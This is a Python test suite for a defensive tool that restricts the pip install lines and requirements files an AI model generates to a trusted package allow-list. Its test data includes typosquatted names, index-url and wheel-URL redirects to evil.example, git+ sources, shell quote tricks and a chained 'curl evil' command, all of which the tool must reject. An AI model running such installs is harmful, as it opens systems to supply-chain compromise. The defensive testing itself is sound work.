"""Unit and property tests for the core library (run: python -m pytest -q tests/)."""
import math, os, random, sys

sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", "code"))
from depbound.names import NameIndex, normalize, norm_char_step          # noqa: E402
from depbound.constrained import SlotAutomaton, TokenTrie, FREE, VALUE_OPTS  # noqa: E402
import re                                                               # noqa: E402
from depbound.passk import pass_at_k                                    # noqa: E402
from depbound import game                                               # noqa: E402

TRUSTED = ["requests", "numpy", "pandas", "scikit-learn", "Flask", "flask-wtf", "torch"]
T = NameIndex(TRUSTED)
A = SlotAutomaton(T)




def accepts(prefix_text, slot_text):
    st = A.state_from_text(prefix_text)
    for ch in slot_text:
        st = A.step(st, ch)
        if st is None:
            return False
    return True


def test_normalize_pep503():
    assert normalize("Scikit_Learn") == "scikit-learn"
    assert normalize("a..b__c--d") == "a-b-c-d"
    assert norm_char_step("", "-") is None
    assert norm_char_step("ab", "/") is None


def test_index_queries():
    assert T.is_name("flask") and T.is_name("scikit-learn")
    assert T.is_prefix("sci") and not T.is_prefix("scz")
    assert T.extensions("flask") == ["flask", "flask-wtf"]
    assert T.uniqueness_point("torch") == "t"
    assert T.uniqueness_point("flask") is None      # flask-wtf extends it


def test_pip_line_trusted_accepted():
    assert accepts("$ pip install ", "requests numpy==1.26 scikit_learn\n")
    assert accepts("$ pip install ", "Flask-WTF>=1.0 torch\n")


def test_pip_line_untrusted_rejected():
    assert not accepts("$ pip install ", "requestz\n")
    assert not accepts("$ pip install ", "requests-toolbelt\n")   # prefix of nothing trusted
    assert not accepts("$ pip install ", "flas\n")               # incomplete name cannot end


def test_bypass_rejected():
    assert not accepts("$ pip install ", "--index-url https://evil.example/simple requests\n")
    assert not accepts("$ pip install ", "requests @ https://evil.example/r.whl\n")
    assert not accepts("$ pip install ", "git+https://evil.example/x.git\n")


def test_requirements_block():
    pre = "requirements.txt:\n```\n"
    assert accepts(pre, "numpy\npandas>=2\n# comment\n")
    assert not accepts(pre, "numpy\nnot-a-trusted-pkg\n")


def test_free_text_unconstrained():
    st = A.state_from_text("Here is some prose about requestz.")
    assert not A.constrained(st)


def test_trie_mask_soundness_random_walks():
    """Property test of Theorem 1 on a toy vocabulary: sampling only allowed tokens always
    yields trusted names, and the mask is never empty inside a slot (non-blocking)."""
    vocab = ["\n", " ", "==", "1", "."] + list("abcdefghijklmnopqrstuvwxyz-_") + \
            ["req", "uests", "num", "py", "pan", "das", "sci", "kit", "learn", "fl", "ask", "wtf", "tor", "ch", "zz"]
    trie = TokenTrie(vocab)
    rng = random.Random(0)
    for _ in range(300):
        text = "$ pip install "
        for _ in range(40):
            st = A.state_from_text(text)
            if not A.constrained(st):
                break
            allowed = trie.allowed(A, st)
            assert allowed or A.accepts_eos(st), "empty mask inside a slot"
            if not allowed:
                break
            text += vocab[rng.choice(allowed)]
        line = text.split("pip install ", 1)[1]
        complete = line.split("\n")[0] if "\n" in line else line.rsplit(" ", 1)[0] if " " in line else ""
        toks = complete.split()
        for i, tok in enumerate(toks):
            if tok.startswith("-") or tok == "." or (i and toks[i - 1] in VALUE_OPTS):
                continue
            name = re.split(r"[\[\]=<>!~;,@*]", tok)[0]
            assert T.is_name(normalize(name)), (text, tok)


def test_pass_at_k():
    assert pass_at_k(10, 10, 1) == 1.0
    assert pass_at_k(10, 0, 5) == 0.0
    assert math.isclose(pass_at_k(10, 3, 1), 0.3)
    assert math.isclose(pass_at_k(5, 1, 2), 1 - (4 * 3) / (5 * 4))


def test_game_threshold_monotone():
    p = dict(mu=0.05, phi=0.3, rho=0.9, gamma=1.0, c_over_v=5.0)
    t = [game.threshold(s, 30, p) for s in (0.0, 0.5, 0.9)]
    assert t[0] < t[1] < t[2]
    ta = [game.threshold(0.9, a, p) for a in (0, 30, 180)]
    assert ta[0] <= ta[1] <= ta[2]
    assert game.threshold(1.0, 1e9, dict(p, phi=0.0)) == math.inf or game.threshold(1.0, 1e9, dict(p, phi=0.0)) > 1e6


def test_local_paths():
    assert accepts("$ pip install ", "-e .\n")                 # current project
    assert accepts("$ pip install ", ". requests\n")
    for bad in ["./evil\n", "../evil\n", ".evil\n", "/tmp/evil.whl\n", "~/evil\n"]:
        assert not accepts("$ pip install ", bad), bad


def test_quote_concatenation_is_one_word():
    # the shell joins torch'vision-x' into torchvision-x, which is not trusted
    assert not accepts("$ pip install ", "torch'vision-x'\n")
    assert accepts("$ pip install ", "'requests' \"numpy\"\n")
    assert accepts("$ pip install ", "requests'>=2'\n")


def test_abbreviated_and_clustered_index_options():
    for bad in ["--index-u=https://evil.example/simple requests\n", "--extra-index https://e.example x\n",
                "-ihttps://evil.example/simple requests\n", "-qi https://evil.example/simple requests\n",
                "-'-index-url'=https://evil.example requests\n", "--find-l=/tmp requests\n",
                "-r https://evil.example/req.txt\n", "--requirement=https://evil.example/r.txt\n"]:
        assert not accepts("$ pip install ", bad), bad
    for ok in ["--pre requests\n", "-U requests\n", "--upgrade --user numpy\n", "-r requirements.txt\n",
               "--no-deps torch\n"]:
        assert accepts("$ pip install ", ok), ok


# ----- independent judge (shell + PEP 508), and agreement with the automaton -----
from depbound.judge import judge_pip_line, judge_requirements_block   # noqa: E402

TSET = {normalize(n) for n in TRUSTED}


def test_judge_basic():
    assert judge_pip_line("requests numpy==1.2\n", TSET)["violation"] is False
    assert judge_pip_line("requestz\n", TSET)["violation"] is True
    assert judge_pip_line("torch'vision-x'\n", TSET)["violation"] is True
    assert judge_pip_line("requests --index-u=https://e.example/s\n", TSET)["violation"] is True
    assert judge_pip_line("requests]x numpy\n", TSET)["status"] == "invalid"       # pip aborts: nothing installed
    assert judge_pip_line("requests 'numpy\n", TSET)["status"] == "unterminated_quote"
    assert judge_pip_line("requests && curl evil\n", TSET)["installs"] == ["requests"]
    assert judge_pip_line("-r https://e.example/r.txt\n", TSET)["violation"] is True
    assert judge_requirements_block("numpy\npandas>=2\n```\nevil\n", TSET)["violation"] is False
    assert judge_requirements_block("numpy\nevil-pkg\n", TSET)["violation"] is True
    assert judge_requirements_block("--extra-index-url https://e.example\nnumpy\n", TSET)["violation"] is True


def test_automaton_never_accepts_a_judged_violation_fuzz():
    """Differential fuzzing: random strings over a hostile alphabet. Whenever the automaton accepts a
    complete pip line, the independent judge must not find an untrusted install."""
    rng = random.Random(1)
    pieces = ["requests", "numpy", "torch", "flask", "-wtf", "vision", "x", "'", '"', " ", "==1", ">=2", "[a]",
              "@", "https://e.example/p", "-i", "--index-u", "=", "-r", "-q", ".", "/", "..", ";", "&&", "\\\\",
              "-e", "git+", "-", "_", "f", "i"]
    checked = 0
    for _ in range(20000):
        line = "".join(rng.choice(pieces) for _ in range(rng.randint(1, 8))) + "\n"
        if accepts("$ pip install ", line):
            checked += 1
            v = judge_pip_line(line, TSET)
            assert not v["violation"], (line, v)
    assert checked > 200


def test_option_allow_list():
    ok = ["-e .\n", "--editable .\n", "-r requirements.txt requests\n", "-t /tmp/t numpy\n", "-U -q requests\n",
          "--user --pre torch\n", "requests && echo ok\n"]
    bad = ["-e ./x\n", "-e\n", "-r\n", "-r 'x'\n", "-r https://e.example/r.txt\n", "-Uq requests\n",
           "--upg requests\n", "-e -svn+\n", "-t=x ./y\n", "--editable=.\n", "-'U' requests\n", "--prefix=$HOME\n"]
    for line in ok:
        assert accepts("$ pip install ", line), line
    for line in bad:
        assert not accepts("$ pip install ", line), line


def test_requirements_line_is_one_requirement():
    pre = "requirements.txt:\n```\n"
    assert accepts(pre, "numpy ; python_version>'3'\npandas >=2 # pinned\n")
    for bad in ["numpy evil\n", "numpy --find-links ./w\n", "numpy @ x\n", "numpy;x:y\n",
                "numpy`\nevil\n", "-e .\n", "numpy --hash=sha256:ab\n"]:
        assert not accepts(pre, bad), bad
